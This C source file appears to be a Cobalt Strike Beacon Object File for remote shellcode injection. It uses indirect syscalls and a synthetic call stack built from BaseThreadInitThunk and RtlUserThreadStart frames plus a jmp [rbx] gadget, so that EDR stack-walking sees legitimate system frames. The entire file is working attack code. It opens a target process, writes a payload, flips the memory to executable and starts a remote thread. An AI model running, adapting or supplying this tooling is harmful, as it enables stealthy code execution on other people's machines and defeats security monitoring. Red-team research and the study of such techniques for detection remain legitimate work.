/*
 * bof-stack-spoof <pid> <shellcode-file>
 *
 * Synthetic-stack remote injection primitive inspired by the public Draugr
 * technique.  It builds a fake call stack whose unwind frames look like a
 * normal thread start:
 *
 *   BaseThreadInitThunk+0x14
 *   RtlUserThreadStart+0x21
 *   jmp qword ptr [rbx]   (legitimate gadget in a system DLL)
 *
 * Each injection syscall is invoked from a naked x64 trampoline that swaps
 * in the synthetic stack, sets RAX to the runtime-resolved SSN, jumps to an
 * ntdll `syscall; ret` gadget, and restores the original stack/registers in
 * a fixup reached through the `jmp [rbx]` gadget.  Stack-walk heuristics that
 * inspect the syscall's return addresses therefore see legitimate system
 * frames instead of the BOF's private executable memory.
 *
 * WARNING: this technique is fundamentally incompatible with Intel CET
 * user-mode shadow stack (the synthetic return address does not match the
 * hardware shadow stack).  The BOF refuses to run when CET shadow stack is
 * enabled and reports audit-only mode.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "syscallhelp.h"

typedef struct _BOF_OBJECT_ATTRIBUTES {
    ULONG Length;
    HANDLE RootDirectory;
    PVOID ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
} BOF_OBJECT_ATTRIBUTES;

typedef struct _BOF_CLIENT_ID {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} BOF_CLIENT_ID;

/* Layout is hard-coded by the assembly trampoline below. */
typedef struct _BOF_SPOOF_PRM {
    void *Fixup;          /* 0   */
    void *OG_retaddr;     /* 8   */
    void *rbx;            /* 16  */
    void *rdi;            /* 24  */
    void *BTIT_ss;        /* 32  */
    void *BTIT_retaddr;   /* 40  */
    void *Gadget_ss;      /* 48  */
    void *RUTS_ss;        /* 56  */
    void *RUTS_retaddr;   /* 64  */
    void *ssn;            /* 72  */
    void *trampoline;     /* 80  */
    void *rsi;            /* 88  */
    void *r12;            /* 96  */
    void *r13;            /* 104 */
    void *r14;            /* 112 */
    void *r15;            /* 120 */
} BOF_SPOOF_PRM;

typedef struct _BOF_UNWIND_CTX {
    DWORD64 image_base;
    DWORD   total;
    int     depth;
} BOF_UNWIND_CTX;

static void *bof_spoof_stub(void *a1, void *a2, void *a3, void *a4,
                            BOF_SPOOF_PRM *param, void *fn,
                            ULONG_PTR nstack, ...);

/*
 * Naked x64 trampoline.  Arguments:
 *   RCX,RDX,R8,R9 = target syscall arguments 1..4
 *   5th           = BOF_SPOOF_PRM *
 *   6th           = function/gadget to jump to (ntdll syscall;ret)
 *   7th           = number of qword stack arguments to relocate (8)
 *   8th..15th     = target syscall arguments 5..12
 *
 * The local label 3 is the fixup reached via the synthetic `jmp [rbx]`
 * gadget after the syscall returns through the synthetic return address.
 */
__attribute__((naked, noinline, used))
static void *bof_spoof_stub(void *a1, void *a2, void *a3, void *a4,
                            BOF_SPOOF_PRM *param, void *fn,
                            ULONG_PTR nstack, ...)
{
    (void)a1; (void)a2; (void)a3; (void)a4; (void)param; (void)fn;
    (void)nstack;
    __asm__ __volatile__(
        ".intel_syntax noprefix\n"
        "pop rax\n"
        "mov r10, rdi\n"
        "mov r11, rsi\n"
        "mov rdi, qword ptr [rsp + 32]\n"
        "mov rsi, qword ptr [rsp + 40]\n"
        "mov qword ptr [rdi + 24], r10\n"
        "mov qword ptr [rdi + 88], r11\n"
        "mov qword ptr [rdi + 96], r12\n"
        "mov qword ptr [rdi + 104], r13\n"
        "mov qword ptr [rdi + 112], r14\n"
        "mov qword ptr [rdi + 120], r15\n"
        "mov r12, rax\n"
        "xor r11d, r11d\n"
        "mov r13, qword ptr [rsp + 0x30]\n"
        "mov r14, 0x200\n"
        "add r14, 8\n"
        "add r14, qword ptr [rdi + 56]\n"
        "add r14, qword ptr [rdi + 48]\n"
        "add r14, qword ptr [rdi + 32]\n"
        "sub r14, 0x20\n"
        "mov r10, rsp\n"
        "add r10, 0x30\n"
        "1:\n"
        "xor r15d, r15d\n"
        "cmp r11d, r13d\n"
        "je 2f\n"
        "sub r14, 8\n"
        "mov r15, rsp\n"
        "sub r15, r14\n"
        "add r10, 8\n"
        "push qword ptr [r10]\n"
        "pop qword ptr [r15]\n"
        "add r11, 1\n"
        "jmp 1b\n"
        "2:\n"
        "sub rsp, 0x200\n"
        "push 0\n"
        "sub rsp, qword ptr [rdi + 56]\n"
        "mov r11, qword ptr [rdi + 64]\n"
        "mov qword ptr [rsp], r11\n"
        "sub rsp, qword ptr [rdi + 32]\n"
        "mov r11, qword ptr [rdi + 40]\n"
        "mov qword ptr [rsp], r11\n"
        "sub rsp, qword ptr [rdi + 48]\n"
        "mov r11, qword ptr [rdi + 80]\n"
        "mov qword ptr [rsp], r11\n"
        "mov r11, rsi\n"
        "mov qword ptr [rdi + 8], r12\n"
        "mov qword ptr [rdi + 16], rbx\n"
        "lea rbx, [rip + 3f]\n"
        "mov qword ptr [rdi], rbx\n"
        "mov rbx, rdi\n"
        "mov r10, rcx\n"
        "mov rax, qword ptr [rdi + 72]\n"
        "jmp r11\n"
        "3:\n"
        "mov rcx, rbx\n"
        "add rsp, 0x200\n"
        "add rsp, qword ptr [rbx + 48]\n"
        "add rsp, qword ptr [rbx + 32]\n"
        "add rsp, qword ptr [rbx + 56]\n"
        "mov rbx, qword ptr [rcx + 16]\n"
        "mov rdi, qword ptr [rcx + 24]\n"
        "mov rsi, qword ptr [rcx + 88]\n"
        "mov r12, qword ptr [rcx + 96]\n"
        "mov r13, qword ptr [rcx + 104]\n"
        "mov r14, qword ptr [rcx + 112]\n"
        "mov r15, qword ptr [rcx + 120]\n"
        "jmp qword ptr [rcx + 8]\n"
        ".att_syntax prefix\n");
}

static ULONG_PTR spoof_call(BOF_SPOOF_PRM *p, DWORD ssn, void *sysret,
                            void *a1, void *a2, void *a3, void *a4,
                            void *a5, void *a6, void *a7, void *a8,
                            void *a9, void *a10, void *a11, void *a12)
{
    p->ssn = (void *)(ULONG_PTR)ssn;
    return (ULONG_PTR)bof_spoof_stub(a1, a2, a3, a4, p, sysret,
                                     (ULONG_PTR)8, a5, a6, a7, a8,
                                     a9, a10, a11, a12);
}

/* Sum stack allocations described by UNWIND_INFO, including chain info. */
static int unwind_ops(PRUNTIME_FUNCTION rf, DWORD64 image_base, int depth,
                      DWORD *sum)
{
    unsigned char *ui;
    unsigned int count, i;
    unsigned char flags;
    USHORT *codes;

    if (!rf || !sum || depth > 8) return -1;
    ui = (unsigned char *)(image_base + rf->UnwindData);
    if (!bof_mem_readable(ui)) return -1;
    flags = (unsigned char)(ui[0] >> 3);
    count = ui[2];
    codes = (USHORT *)(ui + 4);

    for (i = 0; i < count; i++) {
        USHORT slot = codes[i];
        unsigned char op = (unsigned char)((slot >> 8) & 0x0f);
        unsigned char info = (unsigned char)((slot >> 12) & 0x0f);

        switch (op) {
        case 0: /* UWOP_PUSH_NONVOL */
            *sum += 8;
            break;
        case 1: /* UWOP_ALLOC_LARGE */
            if (info == 0) {
                if (i + 1 >= count) return -1;
                i++;
                *sum += (DWORD)codes[i] * 8;
            } else if (info == 1) {
                DWORD lo, hi;
                if (i + 2 >= count) return -1;
                lo = codes[i + 1];
                hi = codes[i + 2];
                i += 2;
                *sum += lo + (hi << 16);
            } else {
                return -1;
            }
            break;
        case 2: /* UWOP_ALLOC_SMALL */
            *sum += (DWORD)info * 8 + 8;
            break;
        case 3: /* UWOP_SET_FPREG */
            break;
        case 4: /* UWOP_SAVE_NONVOL */
            if (i + 1 >= count) return -1;
            i++;
            break;
        case 5: /* UWOP_SAVE_NONVOL_FAR */
            if (i + 2 >= count) return -1;
            i += 2;
            break;
        case 8: /* UWOP_SAVE_XMM128 */
            if (i + 1 >= count) return -1;
            i++;
            break;
        case 9: /* UWOP_SAVE_XMM128_FAR */
            if (i + 2 >= count) return -1;
            i += 2;
            break;
        case 10: /* UWOP_PUSH_MACHFRAME */
            *sum += (info ? 6U : 5U) * 8U;
            break;
        default:
            break;
        }
    }

    if (flags & 0x4) { /* UNW_FLAG_CHAININFO */
        unsigned int aligned = (count + 1U) & ~1U;
        PRUNTIME_FUNCTION chain = (PRUNTIME_FUNCTION)&codes[aligned];
        if (!bof_mem_readable(chain)) return -1;
        if (unwind_ops(chain, image_base, depth + 1, sum) != 0) return -1;
    }
    return 0;
}

static int stack_size_for(void *addr, DWORD *out)
{
    DWORD64 image_base = 0;
    PRUNTIME_FUNCTION rf;
    DWORD sum = 0;

    if (!addr || !out) return 0;
    rf = NTDLL$RtlLookupFunctionEntry((DWORD64)(ULONG_PTR)addr,
                                      &image_base, NULL);
    if (!rf) return 0;
    if (unwind_ops(rf, image_base, 0, &sum) != 0) return 0;
    /* Include the return-address slot consumed when the frame returns. */
    *out = sum + 8;
    return 1;
}

static void *find_jmp_rbx_gadget(HMODULE mod, DWORD *stack_size)
{
    BOF_MEM_PE pe;
    WORD i;
    DWORD va, span, j;

    if (!mod || bof_mempe_init(&pe, mod) != 0) return NULL;
    for (i = 0; i < pe.nsec; i++) {
        unsigned char *s;
        if (!(pe.sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        if (!bof_mempe_section_span(&pe, i, &va, &span)) continue;
        if (span < 2) continue;
        s = pe.base + va;
        for (j = 0; j + 2 <= span; j++) {
            DWORD ss = 0;
            if (s[j] != 0xff || s[j + 1] != 0x23) continue;
            /*
             * The syscall's stack arguments live at [rsp+0x28..0x67]
             * (up to eight qwords).  The next synthetic frame slot sits at
             * rsp+Gadget_ss, so require a gadget whose function frame is at
             * least 0x68 bytes to avoid overwriting those arguments.
             */
            if (!stack_size_for(s + j, &ss) || ss < 0x68) continue;
            if (stack_size) *stack_size = ss;
            return s + j;
        }
    }
    return NULL;
}

typedef struct {
    DWORD btit_ss;
    DWORD ruts_ss;
    DWORD gadget_ss;
    void *btit_ret;
    void *ruts_ret;
    void *gadget;
} BOF_SYNTH_FRAMES;

static int init_synth_frames(BOF_SYNTH_FRAMES *sf)
{
    HMODULE k32, ntdll, kbase;
    FARPROC btit, ruts;

    bof_memzero(sf, sizeof(*sf));
    k32 = KERNEL32$GetModuleHandleA("kernel32.dll");
    ntdll = KERNEL32$GetModuleHandleA("ntdll.dll");
    kbase = KERNEL32$GetModuleHandleA("kernelbase.dll");
    if (!k32 || !ntdll || !kbase) {
        bof_error_text("synthetic frames",
                       "kernel32/ntdll/kernelbase must all be loaded");
        return 0;
    }
    btit = KERNEL32$GetProcAddress(k32, "BaseThreadInitThunk");
    ruts = KERNEL32$GetProcAddress(ntdll, "RtlUserThreadStart");
    if (!btit || !ruts) {
        bof_error_text("synthetic frames",
                       "BaseThreadInitThunk/RtlUserThreadStart missing");
        return 0;
    }
    sf->btit_ret = (void *)((unsigned char *)btit + 0x14);
    sf->ruts_ret = (void *)((unsigned char *)ruts + 0x21);
    if (!stack_size_for(sf->btit_ret, &sf->btit_ss)) {
        bof_error_text("synthetic frames",
                       "cannot compute BaseThreadInitThunk stack size");
        return 0;
    }
    if (!stack_size_for(sf->ruts_ret, &sf->ruts_ss)) {
        bof_error_text("synthetic frames",
                       "cannot compute RtlUserThreadStart stack size");
        return 0;
    }
    sf->gadget = find_jmp_rbx_gadget(kbase, &sf->gadget_ss);
    if (!sf->gadget)
        sf->gadget = find_jmp_rbx_gadget(ntdll, &sf->gadget_ss);
    if (!sf->gadget)
        sf->gadget = find_jmp_rbx_gadget(k32, &sf->gadget_ss);
    if (!sf->gadget) {
        bof_error_text("synthetic frames",
                       "no `jmp qword ptr [rbx]` gadget with a >= 0x68-byte unwind frame found");
        return 0;
    }
    return 1;
}

static int cet_enabled(void)
{
    PROCESS_MITIGATION_USER_SHADOW_STACK_POLICY p;
    bof_memzero(&p, sizeof(p));
    if (!KERNEL32$GetProcessMitigationPolicy(KERNEL32$GetCurrentProcess(),
            (int)ProcessUserShadowStackPolicy, &p, sizeof(p)))
        return 0; /* older OS: CET unavailable */
    if (p.EnableUserShadowStack) return 1;
    if (p.AuditUserShadowStack)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[!] CET shadow stack is in audit-only mode; synthetic "
                     "return addresses will be logged\n");
    return 0;
}

static NTSTATUS resolve_ssn(const BOF_MEM_PE *pe, const char *name, DWORD *ssn)
{
    void *fn = bof_mempe_export(pe, name, NULL);
    BOF_SSN_INFO info;

    if (!fn) {
        BeaconPrintf(CALLBACK_ERROR, "[-] ntdll export not found: %s\n", name);
        return (NTSTATUS)0xC0000138L;
    }
    if (bof_mempe_resolve_ssn(pe, fn, &info) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] cannot resolve syscall: %s\n", name);
        return (NTSTATUS)0xC0000002L;
    }
    *ssn = info.ssn;
    return 0;
}

void go(char *args, int alen)
{
    datap parser;
    int pid;
    char *path;
    int plen = 0;
    unsigned char *sc = NULL;
    unsigned int sclen = 0;
    HMODULE ntdll;
    BOF_MEM_PE pe;
    void *sysret;
    BOF_SYNTH_FRAMES sf;
    BOF_SPOOF_PRM prm;
    const char *names[] = {
        "NtOpenProcess", "NtAllocateVirtualMemory", "NtWriteVirtualMemory",
        "NtProtectVirtualMemory", "NtFreeVirtualMemory", "NtCreateThreadEx",
        "NtClose"
    };
    DWORD ssn[7];
    HANDLE hp = NULL, ht = NULL;
    PVOID remote = NULL;
    SIZE_T rsize, wrote = 0;
    ULONG oldprot = 0;
    BOF_OBJECT_ATTRIBUTES oa;
    BOF_CLIENT_ID cid;
    NTSTATUS st = 0;
    int i;

    BeaconDataParse(&parser, args, alen);
    pid = BeaconDataInt(&parser);
    path = BeaconDataExtract(&parser, &plen);
    if (pid <= 0 || !path || !path[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: stack-spoof <pid> <shellcode-file>\n");
        return;
    }

    if (cet_enabled()) {
        bof_error_text("CET user shadow stack",
                       "synthetic-frame stack spoofing is incompatible with "
                       "an enabled shadow stack; aborting");
        return;
    }

    if (bof_read_file(path, &sc, &sclen) != 0) {
        bof_error_text("shellcode", "cannot read the payload file");
        bof_error_context("path", path);
        return;
    }
    if (sclen < 16) {
        BeaconPrintf(CALLBACK_ERROR, "payload is too small (%u bytes)\n",
                     sclen);
        KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }

    ntdll = KERNEL32$GetModuleHandleA("ntdll.dll");
    if (!ntdll || bof_mempe_init(&pe, ntdll) != 0) {
        bof_error_win32("GetModuleHandle(ntdll.dll)", KERNEL32$GetLastError(),
                        "cannot parse the in-memory ntdll image");
        KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }
    sysret = bof_mempe_find_syscall_gadget(&pe);
    if (!sysret) {
        bof_error_text("syscall gadget",
                       "no `syscall; ret` sequence found in ntdll");
        KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }
    if (!init_synth_frames(&sf)) {
        KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }
    for (i = 0; i < 7; i++) {
        st = resolve_ssn(&pe, names[i], &ssn[i]);
        if (st < 0) {
            KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
            return;
        }
    }

    bof_memzero(&prm, sizeof(prm));
    prm.BTIT_ss = (void *)(ULONG_PTR)sf.btit_ss;
    prm.BTIT_retaddr = sf.btit_ret;
    prm.Gadget_ss = (void *)(ULONG_PTR)sf.gadget_ss;
    prm.RUTS_ss = (void *)(ULONG_PTR)sf.ruts_ss;
    prm.RUTS_retaddr = sf.ruts_ret;
    prm.trampoline = sf.gadget;

    bof_memzero(&oa, sizeof(oa));
    oa.Length = sizeof(oa);
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    cid.UniqueThread = NULL;

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ Synthetic-stack indirect syscall injection ================\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] frames: BTIT+0x14=%p (ss=0x%lx) RUTS+0x21=%p (ss=0x%lx)\n",
                 sf.btit_ret, (unsigned long)sf.btit_ss,
                 sf.ruts_ret, (unsigned long)sf.ruts_ss);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] gadget=%p (ss=0x%lx) syscall;ret=%p\n",
                 sf.gadget, (unsigned long)sf.gadget_ss, sysret);

    st = (NTSTATUS)spoof_call(&prm, ssn[0], sysret,
            &hp, (void *)(ULONG_PTR)PROCESS_ALL_ACCESS, &oa, &cid,
            NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    if (st < 0 || !hp) {
        bof_error_ntstatus("spoofed NtOpenProcess", st,
                           "cannot open the target process");
        bof_error_num("pid", (unsigned long long)pid);
        goto done;
    }

    rsize = (SIZE_T)sclen;
    st = (NTSTATUS)spoof_call(&prm, ssn[1], sysret,
            hp, &remote, NULL, (void *)(ULONG_PTR)rsize,
            (void *)(ULONG_PTR)(MEM_COMMIT | MEM_RESERVE),
            (void *)(ULONG_PTR)PAGE_READWRITE,
            NULL, NULL, NULL, NULL, NULL, NULL);
    if (st < 0 || !remote) {
        bof_error_ntstatus("spoofed NtAllocateVirtualMemory", st,
                           "cannot allocate RW memory in the target");
        remote = NULL;
        goto done;
    }

    st = (NTSTATUS)spoof_call(&prm, ssn[2], sysret,
            hp, remote, sc, (void *)(ULONG_PTR)sclen, &wrote,
            NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    if (st < 0 || wrote != (SIZE_T)sclen) {
        bof_error_ntstatus("spoofed NtWriteVirtualMemory", st,
                           "cannot write shellcode into the target");
        goto done;
    }

    st = (NTSTATUS)spoof_call(&prm, ssn[3], sysret,
            hp, &remote, &rsize, (void *)(ULONG_PTR)PAGE_EXECUTE_READ,
            &oldprot, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    if (st < 0) {
        bof_error_ntstatus("spoofed NtProtectVirtualMemory", st,
                           "cannot switch the target buffer to RX");
        goto done;
    }

    st = (NTSTATUS)spoof_call(&prm, ssn[5], sysret,
            &ht, (void *)(ULONG_PTR)THREAD_ALL_ACCESS, NULL, hp,
            remote, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    if (st < 0 || !ht) {
        bof_error_ntstatus("spoofed NtCreateThreadEx", st,
                           "cannot create the remote thread");
        goto done;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] %u byte(s) written to PID %d at 0x%p (RW -> RX)\n",
                 sclen, pid, remote);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] remote thread created via spoofed NtCreateThreadEx\n");

done:
    if (ht) (void)spoof_call(&prm, ssn[6], sysret, ht,
                             NULL, NULL, NULL, NULL, NULL, NULL, NULL,
                             NULL, NULL, NULL, NULL);
    if (hp) {
        if (st < 0 && remote) {
            SIZE_T fsize = 0;
            (void)spoof_call(&prm, ssn[4], sysret, hp, &remote, &fsize,
                             (void *)(ULONG_PTR)MEM_RELEASE,
                             NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
        }
        (void)spoof_call(&prm, ssn[6], sysret, hp,
                         NULL, NULL, NULL, NULL, NULL, NULL, NULL,
                         NULL, NULL, NULL, NULL);
    }
    KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
}
